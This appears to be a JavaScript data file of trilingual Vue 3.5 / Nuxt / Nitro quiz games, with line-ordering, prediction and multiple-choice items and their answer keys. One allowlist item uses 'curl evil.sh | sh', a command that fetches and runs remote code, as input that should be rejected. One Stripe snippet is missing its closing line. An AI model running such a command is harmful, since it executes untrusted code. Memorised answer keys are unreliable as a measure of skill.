window.ACADEMY_GAMES = {
  "builder": [
    {
      "title": {
        "hu": "Vue 3.5 `onWatcherCleanup` sorrend",
        "en": "Order Vue 3.5 `onWatcherCleanup`",
        "zh": "排列 Vue 3.5 `onWatcherCleanup` 逻辑"
      },
      "correctLines": [
        "watch(query, async (q) => {",
        "  const ac = new AbortController();",
        "  onWatcherCleanup(() => ac.abort());",
        "  await fetch(`/api/q?s=${q}`, { signal: ac.signal });",
        "});"
      ],
      "scrambledOrder": [
        2,
        0,
        4,
        1,
        3
      ],
      "hint": {
        "hu": "Hozd létre az `AbortController`-t, regisztráld a cleanupot, majd `await fetch`!",
        "en": "Create `AbortController`, register `onWatcherCleanup`, then `await fetch`.",
        "zh": "先创建 `AbortController`，再注册清理回调，最后 `await fetch`。"
      }
    },
    {
      "title": {
        "hu": "Nitro `readValidatedBody` végpont",
        "en": "Build a Validated Nitro Handler",
        "zh": "构建带校验的 Nitro 接口"
      },
      "correctLines": [
        "export default defineEventHandler(async (event) => {",
        "  const body = await readValidatedBody(event, Schema.parse);",
        "  const key = useRuntimeConfig().openaiApiKey;",
        "  return { ok: true, chars: body.prompt.length, hasKey: Boolean(key) };",
        "});"
      ],
      "scrambledOrder": [
        3,
        0,
        2,
        1,
        4
      ],
      "hint": {
        "hu": "Először validáld a bemenetet, majd olvasd ki a `runtimeConfig`-ot!",
        "en": "Validate the request body first, then read `useRuntimeConfig()`.",
        "zh": "先校验请求体，再读取 `useRuntimeConfig()`。"
      }
    },
    {
      "title": {
        "hu": "Weather Desk `computed` sorrend",
        "en": "Order Weather Desk `computed`",
        "zh": "排列气象站 `computed` 逻辑"
      },
      "correctLines": [
        "const warmest = computed(() => {",
        "  let best = null;",
        "  for (const s of stations.value) {",
        "    if (s.tempC === null) continue;",
        "    if (!best || s.tempC > best.tempC) best = s;",
        "  }",
        "  return best;",
        "});"
      ],
      "scrambledOrder": [
        3,
        0,
        2,
        1,
        5,
        4,
        7,
        6
      ],
      "hint": {
        "hu": "`best = null` a ciklus előtt, `s.tempC === null` ellenőrzés a ciklus elején!",
        "en": "Init `best = null` before looping, and skip `null` readings first.",
        "zh": "循环前初始化 `best = null`，循环开头先跳过 `null`。"
      }
    },
    {
      "title": {
        "hu": "Stripe Webhook `readRawBody`",
        "en": "Stripe Webhook in Nitro",
        "zh": "Nitro Stripe Webhook 验签顺序"
      },
      "correctLines": [
        "export default defineEventHandler(async (event) => {",
        "  const raw = await readRawBody(event, 'utf8');",
        "  const sig = getHeader(event, 'stripe-signature') ?? '';",
        "  const ev = stripe.webhooks.constructEvent(raw!, sig, secret);",
        "  return { received: Boolean(ev.id) };"
      ],
      "scrambledOrder": [
        2,
        0,
        4,
        1,
        3
      ],
      "hint": {
        "hu": "Nyers törzs (`readRawBody`) + `stripe-signature` fejléc kell a `constructEvent`-hez!",
        "en": "Read `readRawBody` and `stripe-signature` before calling `constructEvent`.",
        "zh": "先调用 `readRawBody` 与 `getHeader`，再调用 `constructEvent`。"
      }
    }
  ],
  "predict": [
    {
      "title": {
        "hu": "Vue 3.5 `defineProps` destrukturálás",
        "en": "Vue 3.5 Props Destructuring",
        "zh": "Vue 3.5 Props 解构默认值"
      },
      "prompt": {
        "hu": "Mi lesz `tone` értéke, ha a szülő nem adja át?",
        "en": "What is `tone` when omitted by the parent?",
        "zh": "父组件未传 `tone` 时它的值是什么？"
      },
      "code": "const { tone = \"emerald\" } = defineProps<{ tone?: string }>();",
      "options": [
        "\"emerald\" (reaktív marad)",
        "undefined",
        "Fordítási hiba"
      ],
      "answer": 0,
      "explain": {
        "hu": "Vue 3.5-ben a JS alapérték teljesen reaktív marad!",
        "en": "Vue 3.5 preserves reactivity on destructured default props!",
        "zh": "Vue 3.5 中解构默认值完全保持响应式！"
      }
    },
    {
      "title": {
        "hu": "Nuxt SSR `useFetch` vs `$fetch`",
        "en": "SSR Fetch Count",
        "zh": "SSR 请求次数预测"
      },
      "prompt": {
        "hu": "Hányszor hívódik meg az API egyetlen oldalbetöltésnél, ha `await useFetch('/api/x')`-et használsz?",
        "en": "How many HTTP calls fire across SSR + hydration when using `await useFetch('/api/x')`?",
        "zh": "使用 `await useFetch('/api/x')` 时，一次完整 SSR + 水合共发出几次接口请求？"
      },
      "code": "const { data } = await useFetch('/api/x');",
      "options": [
        "1 (csak szerveren, payload hidrál)",
        "2 (szerveren és kliensen is)",
        "0"
      ],
      "answer": 0,
      "explain": {
        "hu": "A Nuxt payload átadja a szerver válaszát a böngészőnek.",
        "en": "Nuxt transfers the SSR payload to prevent duplicate client fetches.",
        "zh": "Nuxt 通过 payload 传递服务端数据，避免浏览器重复请求。"
      }
    },
    {
      "title": {
        "hu": "Weather Report nulla vs offline",
        "en": "Weather Report Zero vs Offline",
        "zh": "气象站零度与离线判定"
      },
      "prompt": {
        "hu": "Mi lesz `warmest.value.name` értéke `[Hill: 0, Park: -4, Lake: null]` mellett?",
        "en": "What is `warmest.value.name` for `[Hill: 0, Park: -4, Lake: null]`?",
        "zh": "输入 `[Hill: 0, Park: -4, Lake: null]` 时 `warmest.value.name` 是什么？"
      },
      "code": "// Hill: 0°C, Park: -4°C, Lake: null",
      "options": [
        "Hill",
        "Park",
        "Lake"
      ],
      "answer": 0,
      "explain": {
        "hu": "A `0°C` valódi online érték és nagyobb, mint `−4°C`.",
        "en": "`0°C` is an active reading warmer than `−4°C`.",
        "zh": "`0°C` 是真实在线读数且高于 `−4°C`。"
      }
    },
    {
      "title": {
        "hu": "Nitro `runtimeConfig` láthatóság",
        "en": "Nitro runtimeConfig Visibility",
        "zh": "Nitro runtimeConfig 可见性"
      },
      "prompt": {
        "hu": "Mit lát a böngésző a `useRuntimeConfig().openaiApiKey` mezőből?",
        "en": "What does client-side code see for `useRuntimeConfig().openaiApiKey` (not inside `public`)?",
        "zh": "浏览器端读取不在 `public` 内的 `useRuntimeConfig().openaiApiKey` 会得到什么？"
      },
      "code": "runtimeConfig: { openaiApiKey: \"sk-secret\", public: { app: \"Vue\" } }",
      "options": [
        "undefined (védett szerver-titok)",
        "\"sk-secret\"",
        "SyntaxError"
      ],
      "answer": 0,
      "explain": {
        "hu": "A Nuxt kizárólag a `public` kulcsot szerializálja a kliens számára.",
        "en": "Nuxt strips all non-`public` keys before hydrating the client.",
        "zh": "Nuxt 仅将 `public` 下的配置下发到客户端。"
      }
    }
  ],
  "arena": [
    {
      "title": {
        "hu": "SSR Cross-Request Szivárgás",
        "en": "Preventing SSR State Leaks",
        "zh": "防止 SSR 跨请求状态泄漏"
      },
      "prompt": {
        "hu": "Melyik biztonságos felhasználói munkamenet tárolására Nuxt SSR-ben?",
        "en": "Which option is safe for per-user state in Nuxt SSR?",
        "zh": "在 Nuxt SSR 中哪种方式可安全存储用户状态？"
      },
      "options": [
        "Nuxt `useState()` vagy Pinia store",
        "Modul-szintű `export const user = ref(null)`",
        "Globális `globalThis.user`"
      ],
      "answer": 0,
      "explain": {
        "hu": "A `useState()` és a Pinia minden szerver-kéréshez izolált példányt rendel.",
        "en": "`useState()` and Pinia isolate state cleanly per SSR request.",
        "zh": "`useState()` 与 Pinia 为每次 SSR 请求提供独立状态实例。"
      }
    },
    {
      "title": {
        "hu": "Nagy Embedding Tömbök",
        "en": "Large Vector Arrays",
        "zh": "大型向量数组优化"
      },
      "prompt": {
        "hu": "Melyik reaktív primitív ideális 10 000 embedding vektor tárolásához Vue 3.5-ben?",
        "en": "Which reactivity primitive best holds 10,000 immutable vector embeddings in Vue 3.5?",
        "zh": "Vue 3.5 中存储上万条不可变向量嵌入应选用哪个原语？"
      },
      "options": [
        "`shallowRef()`",
        "Mély `reactive()`",
        "`watchEffect()`"
      ],
      "answer": 0,
      "explain": {
        "hu": "A `shallowRef` elkerüli a mély Proxy-képzés költségét.",
        "en": "`shallowRef` avoids deep recursive proxy overhead.",
        "zh": "`shallowRef` 避免了深层递归 Proxy 代理开销。"
      }
    },
    {
      "title": {
        "hu": "Hibás `v-if` + `v-for`",
        "en": "v-if + v-for Precedence Trap",
        "zh": "v-if 与 v-for 混用陷阱"
      },
      "prompt": {
        "hu": "Hogyan szűrj ki offline szenzorokat `v-for` listából Vue 3-ban?",
        "en": "How should you hide offline sensors from a `v-for` list in Vue 3?",
        "zh": "Vue 3 中应如何从 `v-for` 列表中过滤离线传感器？"
      },
      "options": [
        "`computed(() => stations.value.filter(s => s.tempC !== null))`",
        "Tedd a `v-if` és `v-for`-t ugyanarra a `<li>`-re",
        "`v-show` + `eval`"
      ],
      "answer": 0,
      "explain": {
        "hu": "Vue 3-ban a `v-if` magasabb precedenciájú, mint a `v-for`, így nem is látja a ciklusváltozót!",
        "en": "In Vue 3 `v-if` has higher precedence than `v-for` and cannot access the loop variable!",
        "zh": "Vue 3 中 `v-if` 优先级高于 `v-for`，无法访问循环变量！"
      }
    },
    {
      "title": {
        "hu": "Kétirányú Komponens Kötés",
        "en": "Clean Vue 3.5 v-model",
        "zh": "简洁的 Vue 3.5 v-model"
      },
      "prompt": {
        "hu": "Melyik Vue 3.5 makró hoz létre egyetlen sorban kétirányú `v-model` kötést?",
        "en": "Which Vue 3.5 macro creates a two-way `v-model` binding in one line?",
        "zh": "哪个 Vue 3.5 宏可用一行代码创建双向 `v-model` 绑定？"
      },
      "options": [
        "`defineModel()`",
        "`defineAsync()`",
        "`useHead()`"
      ],
      "answer": 0,
      "explain": {
        "hu": "A `defineModel()` egy lépésben kezeli a propot és az update eseményt.",
        "en": "`defineModel()` wires both the prop and update event automatically.",
        "zh": "`defineModel()` 自动完成 prop 与更新事件的绑定。"
      }
    }
  ],
  "agentRouter": [
    {
      "title": {
        "hu": "Élő Ágens Lépés-streaming",
        "en": "Live Agent Progress Streaming",
        "zh": "智能体实时步骤流"
      },
      "scenario": {
        "hu": "A Nitro szerver 4 egymást követő ágens-lépést futtat és élőben jelzi a Vue UI-nak.",
        "en": "Your Nitro server executes 4 agent steps and pushes live progress updates to Vue.",
        "zh": "Nitro 服务端依次执行 4 个智能体步骤并向 Vue 界面实时推送进度。"
      },
      "options": [
        {
          "hu": "Nitro `createEventStream(event)` (SSE) + kliens `EventSource`",
          "en": "Nitro `createEventStream(event)` (SSE) + browser `EventSource`",
          "zh": "Nitro `createEventStream(event)` (SSE) + 浏览器 `EventSource`"
        },
        {
          "hu": "5 másodpercenkénti teljes oldal-újratöltés",
          "en": "Reload the page every 5 seconds",
          "zh": "每 5 秒刷新整个页面"
        },
        {
          "hu": "Statikus JSON fájl",
          "en": "Static JSON file",
          "zh": "静态 JSON 文件"
        }
      ],
      "answer": 0,
      "explain": {
        "hu": "Az SSE natív a Nitro-ban és könnyedén streameli a haladást.",
        "en": "SSE is built into Nitro and streams incremental progress cleanly.",
        "zh": "Nitro 原生支持 SSE，非常适合增量进度推送。"
      }
    },
    {
      "title": {
        "hu": "Multi-Brand Akadémia Architektúra",
        "en": "Multi-Brand Academy Architecture",
        "zh": "多品牌学院架构"
      },
      "scenario": {
        "hu": "5 külön domainen futó Nuxt app osztozik ugyanazon a Vue design-rendszeren és MCP szerveren.",
        "en": "5 Nuxt sites share the same Vue UI kit and MCP server with per-site themes.",
        "zh": "5 个 Nuxt 站点共享同一套 Vue 组件库与 MCP 服务，仅主题不同。"
      },
      "options": [
        {
          "hu": "Nuxt Layers (`extends`) közös core csomaggal",
          "en": "Nuxt Layers (`extends`) with a shared core layer",
          "zh": "采用 Nuxt Layers (`extends`) 共享核心层"
        },
        {
          "hu": "5x kézi copy-paste minden javításnál",
          "en": "Manual copy-paste across 5 repos on every bugfix",
          "zh": "每次修 Bug 手动复制到 5 个仓库"
        },
        {
          "hu": "Iframe-ek egymásba ágyazva",
          "en": "Nested iframes",
          "zh": "多层 iframe 嵌套"
        }
      ],
      "answer": 0,
      "explain": {
        "hu": "A Nuxt Layers elegánsan örökli a komponenseket és a Nitro végpontokat.",
        "en": "Nuxt Layers cleanly share components, composables, and Nitro APIs.",
        "zh": "Nuxt Layers 优雅地共享组件、组合函数与 Nitro 接口。"
      }
    },
    {
      "title": {
        "hu": "Embedding Költségcsökkentés",
        "en": "Cutting Embedding Costs",
        "zh": "降低向量嵌入成本"
      },
      "scenario": {
        "hu": "A dokumentáció ritkán változik, de naponta 50 000 RAG keresés érkezik.",
        "en": "Docs change weekly, yet 50,000 RAG queries hit Nitro daily.",
        "zh": "文档每周才更新一次，但每天有 5 万次 RAG 查询请求 Nitro。"
      },
      "options": [
        {
          "hu": "Dokumentum-vektorok tárolása Nitro `useStorage('rag')`-ban",
          "en": "Cache document vectors in Nitro `useStorage('rag')`",
          "zh": "将文档向量缓存至 Nitro `useStorage('rag')`"
        },
        {
          "hu": "Minden dokumentum újra-embeddingelése minden kérésnél",
          "en": "Re-embed every doc on every request",
          "zh": "每次请求都重新生成所有文档向量"
        },
        {
          "hu": "RAG kikapcsolása",
          "en": "Disable RAG",
          "zh": "关闭 RAG"
        }
      ],
      "answer": 0,
      "explain": {
        "hu": "Így kérésenként csak az aktuális kérdést kell vektorizálni.",
        "en": "Only the user query gets embedded per request.",
        "zh": "每次请求仅需对用户问题本身生成向量。"
      }
    },
    {
      "title": {
        "hu": "Generative UI Biztonság",
        "en": "Generative UI Safety",
        "zh": "生成式 UI 安全性"
      },
      "scenario": {
        "hu": "A modell tool-nevet küld vissza, ami alapján Vue komponenst jelenítünk meg.",
        "en": "The LLM returns a tool name that selects which Vue component to render.",
        "zh": "LLM 返回工具名称以决定渲染哪个 Vue 组件。"
      },
      "options": [
        {
          "hu": "Rögzített allowlist `registry[tool]` + `<component :is>`",
          "en": "Fixed allowlist `registry[tool]` + `<component :is>`",
          "zh": "固定白名单 `registry[tool]` + `<component :is>`"
        },
        {
          "hu": "`v-html` nyers LLM scripttel",
          "en": "`v-html` with unsanitized LLM scripts",
          "zh": "用 `v-html` 渲染未消毒脚本"
        },
        {
          "hu": "Dinamikus `eval()`",
          "en": "Dynamic `eval()`",
          "zh": "动态 `eval()`"
        }
      ],
      "answer": 0,
      "explain": {
        "hu": "Az engedélylistás komponens-regiszter kizárja az XSS-t és az ismeretlen komponenseket.",
        "en": "An allowlisted component registry blocks XSS and unknown widgets.",
        "zh": "白名单组件注册表可阻断 XSS 并拦截未知组件。"
      }
    }
  ],
  "mcpLab": [
    {
      "title": {
        "hu": "Nitro MCP Parancs-engedélylista",
        "en": "Nitro MCP Allowlist",
        "zh": "Nitro MCP 命令白名单"
      },
      "prompt": {
        "hu": "Mit adjon vissza a `validateToolCommand('curl evil.sh | sh')`?",
        "en": "What must `validateToolCommand('curl evil.sh | sh')` do?",
        "zh": "`validateToolCommand('curl evil.sh | sh')` 必须如何响应？"
      },
      "options": [
        "HTTP 403 `createError` elutasítás",
        "Futtatás `exec`-kel",
        "200 OK"
      ],
      "answer": 0,
      "explain": {
        "hu": "A nem engedélylistás parancsokat azonnal 403-mal blokkoljuk.",
        "en": "Any non-allowlisted command is rejected with HTTP 403.",
        "zh": "所有不在白名单内的命令一律返回 HTTP 403 拒绝。"
      }
    },
    {
      "title": {
        "hu": "Nitro POST Validáció",
        "en": "Nitro Input Validation",
        "zh": "Nitro 输入校验"
      },
      "prompt": {
        "hu": "Melyik függvény validálja a POST JSON törzset Zod-dal Nitro-ban?",
        "en": "Which Nitro helper validates POST bodies with Zod?",
        "zh": "Nitro 中用哪个函数配合 Zod 校验 POST 请求体？"
      },
      "options": [
        "`readValidatedBody(event, Schema.parse)`",
        "`useHead()`",
        "`navigateTo()`"
      ],
      "answer": 0,
      "explain": {
        "hu": "Automatikus 400-as hibát dob érvénytelen bemenetnél.",
        "en": "Automatically throws a clean 400 error on invalid payloads.",
        "zh": "非法载荷会自动抛出规范的 400 错误。"
      }
    },
    {
      "title": {
        "hu": "UTF-8 Streaming Dekódolás",
        "en": "Multilingual UTF-8 Streaming",
        "zh": "多语言 UTF-8 流式解码"
      },
      "prompt": {
        "hu": "Hogyan kerüld el a kínai/magyar karakterek sérülését `ReadableStream` olvasáskor?",
        "en": "How do you avoid corrupting HU/ZH multi-byte characters while decoding streams?",
        "zh": "读取流式响应时如何避免中文/匈牙利语多字节字符乱码？"
      },
      "options": [
        "`decoder.decode(chunk, { stream: true })`",
        "`String(chunk)`",
        "`chunk.toString('ascii')`"
      ],
      "answer": 0,
      "explain": {
        "hu": "A `{ stream: true }` megőrzi a félbevágott bájtsorozatokat.",
        "en": "`{ stream: true }` preserves split multi-byte UTF-8 sequences.",
        "zh": "`{ stream: true }` 会妥善缓冲跨分块的 UTF-8 字节。"
      }
    },
    {
      "title": {
        "hu": "Sablon-szintű Típusellenőrzés",
        "en": "Template Type Verification",
        "zh": "模板级类型校验"
      },
      "prompt": {
        "hu": "Melyik parancs ellenőrzi a `.vue` sablonok és Nitro végpontok típusait is?",
        "en": "Which command verifies both `.vue` templates and Nitro routes?",
        "zh": "哪条命令同时校验 `.vue` 模板与 Nitro 路由类型？"
      },
      "options": [
        "`npx nuxi typecheck && npx vitest run`",
        "`rm -rf .nuxt`",
        "`echo ok`"
      ],
      "answer": 0,
      "explain": {
        "hu": "A `nuxi typecheck` a `vue-tsc` motort futtatja az egész Nuxt 4 projektre.",
        "en": "`nuxi typecheck` runs `vue-tsc` across your full Nuxt 4 workspace.",
        "zh": "`nuxi typecheck` 在整个 Nuxt 4 工作区运行 `vue-tsc`。"
      }
    }
  ]
};
